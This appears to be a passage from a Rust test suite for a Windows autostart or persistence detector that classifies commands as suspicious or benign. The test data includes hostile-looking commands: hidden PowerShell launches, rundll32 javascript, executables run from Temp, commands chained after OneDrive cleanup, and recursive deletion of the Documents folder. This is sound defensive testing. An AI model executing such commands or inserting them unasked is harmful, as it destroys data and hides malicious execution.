        for command in [
            r"cmd.exe /c x",
            r"%COMSPEC% /b /c start powershell -w hidden",
            r"powershell -File C:\x.ps1",
            r"C:\Users\Public\update.exe",
            "\"C:\\Users\\al\\AppData\\Local\\Temp\\x y.exe\" -s",
            r"%TEMP%\x.exe",
            r"rundll32.exe javascript:x",
        ] {
            assert!(
                is_odd_to_start_by_itself(program(command), command),
                "{command}"
            );
        }
        for command in [
            r"C:\Program Files\Steam\steamservice.exe /RunAsService",
            "\"C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe\" /svc",
            r"C:\Windows\system32\svchost.exe -k netsvcs",
            r"C:\Users\al\AppData\Local\Discord\Update.exe",
            r"\SystemRoot\System32\drivers\x.sys",
        ] {
            assert!(
                !is_odd_to_start_by_itself(program(command), command),
                "{command}"
            );
        }
        assert_eq!(
            program(r"C:\Program Files\A B\x.exe -k a.exe"),
            r"C:\Program Files\A B\x.exe"
        );
        assert_eq!(program("\"C:\\a b\\x\" y"), r"C:\a b\x");
        assert_eq!(program("tool arg"), "tool");
    }

    #[test]
    fn what_onedrive_leaves_after_an_update_is_not_odd() {
        let is_odd = |command: &str| is_odd_to_start_by_itself(program(command), command);
        let folder = r"C:\Users\al\AppData\Local\Microsoft\OneDrive";
        let cmd = r"C:\Windows\system32\cmd.exe /q /c";
        for command in [
            format!("{cmd} del /q \"{folder}\\Update\\OneDriveSetup.exe\""),
            format!("{cmd} del /q \"{folder}\\StandaloneUpdater\\OneDriveSetup.exe\""),
            format!("{cmd} rmdir /s /q \"{folder}\\26.222.1116.0003\""),
        ] {
            assert!(!is_odd(&command), "{command}");
        }
        for command in [
            // Something else is behind it, or in its place.
            format!("{cmd} del /q \"{folder}\\a.exe\" & \"{folder}\\b.exe\""),
            format!("{cmd} del /q \"{folder}\\a.exe\"&calc&\"\""),
            format!("{cmd} \"{folder}\\b.exe\""),
            format!("{cmd} start \"{folder}\\b.exe\""),
            // Not its folder.
            format!("{cmd} rmdir /s /q \"C:\\Users\\al\\Documents\""),
            format!("{cmd} rmdir /s /q \"{folder}\\..\\..\\..\\..\\Documents\""),
            // Not the one of Windows.
            format!("C:\\x\\cmd.exe /q /c del /q \"{folder}\\a.exe\""),
        ] {
            assert!(is_odd(&command), "{command}");
        }
    }

    #[test]
    fn a_long_or_strange_command_stops_nothing() {
        let long = format!("powershell {}", "é".repeat(20_000));
        assert_eq!(what("powershell.exe", &long), None);
        assert_eq!(
            what("powershell.exe", "powershell -enc ////"),
            Some(Trace::EncodedCommand)
        );
        assert_eq!(what("powershell.exe", "powershell -enc !!"), None);
    }
}
